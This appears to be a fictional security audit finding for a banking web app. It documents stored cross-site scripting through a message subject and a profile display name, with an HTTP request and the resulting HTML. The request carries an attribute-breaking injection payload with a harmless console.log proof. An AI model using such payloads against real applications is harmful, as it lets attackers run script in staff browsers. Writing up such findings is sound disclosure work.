---
finding: OAFS-0063
finding_revision: 1
fictional: true
groups:
  - name: Support messages
    risk: critical
    rationale: >-
      Any customer could run script in the browser of a support employee, who can open
      every customer account.
    modifiers:
      - id: affects-admin-users
    arrangement: single
    items:
      - type: http-endpoint
        values: {method: POST, path: /api/messages, parameter: subject, role: Customer}
        notes: The script runs on the /staff/inbox page.
  - name: Profile names
    risk: high
    rationale: Any member could run script for other members who viewed a shared list.
    arrangement: single
    items:
      - type: http-endpoint
        values: {method: PUT, path: /api/profile, parameter: display_name, role: Member}
        notes: The script runs on the /lists/shared page.
---

## Technical Details

Input that was saved through `subject` of `POST /api/messages` was later displayed on `/staff/inbox`, within a `title` attribute. The application encoded angle brackets but not quotation marks. The following request saved the input:

```http
POST /api/messages HTTP/1.1
Host: bank.example.com
Content-Type: application/json

{"subject": "Test\" onmouseover=\"console.log(document.domain)", "body": "Test message"}
```

The page contained the script unchanged:

```html
<li title="Test" onmouseover="console.log(document.domain)">Test Customer</li>
```

The script ran when a support employee opened the page and moved the pointer over the message.

The `display_name` value of a profile had the same problem on `/lists/shared`, within the text of a list.
